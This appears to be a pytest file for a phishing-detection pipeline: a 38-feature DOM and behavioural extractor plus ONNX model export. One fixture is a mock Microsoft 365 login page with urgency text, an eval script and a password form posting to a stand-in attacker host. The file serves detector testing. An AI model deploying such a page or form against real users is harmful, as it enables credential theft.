"""Unit and integration tests for the 38-feature extractor and ONNX export pipeline."""

from __future__ import annotations

from pathlib import Path

import numpy as np
import onnxruntime as ort

from src.dataset import build_training_corpus
from src.features import (
    FEATURE_NAMES,
    NUM_FEATURES,
    BehavioralTelemetry,
    extract_dom_and_behavioral_features,
    vectorize_features,
)
from src.train_semantic import train_and_export_semantic
from src.train_tabular import train_and_export_tabular


def test_feature_schema_has_at_least_35_features() -> None:
    assert NUM_FEATURES == 38
    assert len(FEATURE_NAMES) == 38
    assert len(set(FEATURE_NAMES)) == 38


def test_dynamic_cloaked_phishing_triggers_key_features() -> None:
    url = "https://secure-auth-check.xyz/doc/view"
    html = """
    <html>
      <head>
        <title>Microsoft 365 Account Verification</title>
        <link rel="icon" href="https://www.microsoft.com/favicon.ico" />
        <script>const s = atob("aGVsbG8="); eval("void 0");</script>
      </head>
      <body>
        <h1>Microsoft 365</h1>
        <p>Security Alert: Unusual sign-in detected. Verify your account within 24 hours. Time remaining: 04:59.</p>
        <form action="https://drop.evil-collect.top/steal" method="post">
          <input type="hidden" name="token" value="1" />
          <input type="email" name="email" />
          <input type="password" name="password" />
        </form>
      </body>
    </html>
    """
    behavior = BehavioralTelemetry(
        late_injected_form_count=2,
        late_dom_mutation_burst=0.8,
        has_hidden_overlay_modal=1,
        keypress_listener_count=3,
        clipboard_or_contextmenu_block=1,
        submit_hijack_detected=1,
    )
    feats = extract_dom_and_behavioral_features(url, html, behavior)
    vec = vectorize_features(feats)
    assert len(vec) == NUM_FEATURES
    assert feats["suspicious_tld"] == 1.0
    assert feats["title_brand_mismatch"] == 1.0
    assert feats["favicon_cross_origin"] == 1.0
    assert feats["cross_origin_form_action"] == 1.0
    assert feats["late_injected_form_count"] == 2.0
    assert feats["has_hidden_overlay_modal"] == 1.0
    assert feats["urgency_countdown_present"] == 1.0


def test_end_to_end_onnx_export_and_inference(tmp_path: Path) -> None:
    records = build_training_corpus(crawled_jsonl=None, synthetic_count=320, seed=123)
    tab_meta = train_and_export_tabular(records, tmp_path)
    assert tab_meta["metrics"]["roc_auc"] > 0.90
    assert (tmp_path / "tabular_model.onnx").exists()

    tab_sess = ort.InferenceSession(str(tmp_path / "tabular_model.onnx"), providers=["CPUExecutionProvider"])
    sample_x = np.array([records[0].features], dtype=np.float32)
    tab_out = tab_sess.run(None, {tab_sess.get_inputs()[0].name: sample_x})
    assert tab_out[1].shape == (1, 2)

    sem_dir = tmp_path / "semantic"
    sem_meta = train_and_export_semantic(records, sem_dir, epochs=2)
    assert sem_meta["roc_auc_q8"] > 0.85
    assert (sem_dir / "onnx" / "model_quantized.onnx").exists()
    assert (sem_dir / "tokenizer.json").exists()
    assert (sem_dir / "config.json").exists()
